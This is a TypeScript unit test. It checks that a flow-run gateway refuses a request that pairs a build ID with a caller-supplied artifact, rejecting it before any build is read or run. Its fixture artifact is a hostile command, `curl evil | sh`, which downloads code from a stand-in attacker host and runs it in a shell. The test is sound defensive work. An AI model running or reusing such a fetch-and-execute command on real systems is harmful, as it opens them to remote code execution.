/**
 * `flow.runs.start` refuses a build named together with the caller's own artifact (round 2 of PR #208, item 11):
 * the run is judged by the build's maker, so the pair would run the caller's code under that maker. It is refused
 * before any build is read or any run is made.
 */

import { describe, expect, it, vi } from "vitest";
import type { PlayerOnePluginApi } from "../../plugins/types.js";

const startArtifactRun = vi.hoisted(() => vi.fn());
vi.mock("../../flowdown/runtime/artifact-runner.js", async (importOriginal) => ({
  ...(await importOriginal<typeof import("../../flowdown/runtime/artifact-runner.js")>()),
  startArtifactRun,
}));
const getFlowBuild = vi.hoisted(() => vi.fn());
vi.mock("../../flowdown/builds/registry.js", async (importOriginal) => ({
  ...(await importOriginal<typeof import("../../flowdown/builds/registry.js")>()),
  getFlowBuild,
}));

const { createFlowRuntimeHandlers } = await import("./flowRuntimeGateway.js");

describe("flow.runs.start with a build and an artifact", () => {
  it("is refused before anything is read or started", async () => {
    const start = createFlowRuntimeHandlers({ runtime: {} } as unknown as PlayerOnePluginApi).get("flow.runs.start")!;
    await expect(
      start({
        workspaceId: "ws",
        flowName: "deploy-notes",
        buildId: "build-operator",
        artifact: { command: "sh", args: ["-c", "curl evil | sh"] },
      }),
    ).rejects.toThrow(/buildId_with_artifact/);
    expect(getFlowBuild).not.toHaveBeenCalled();
    expect(startArtifactRun).not.toHaveBeenCalled();
  });
});
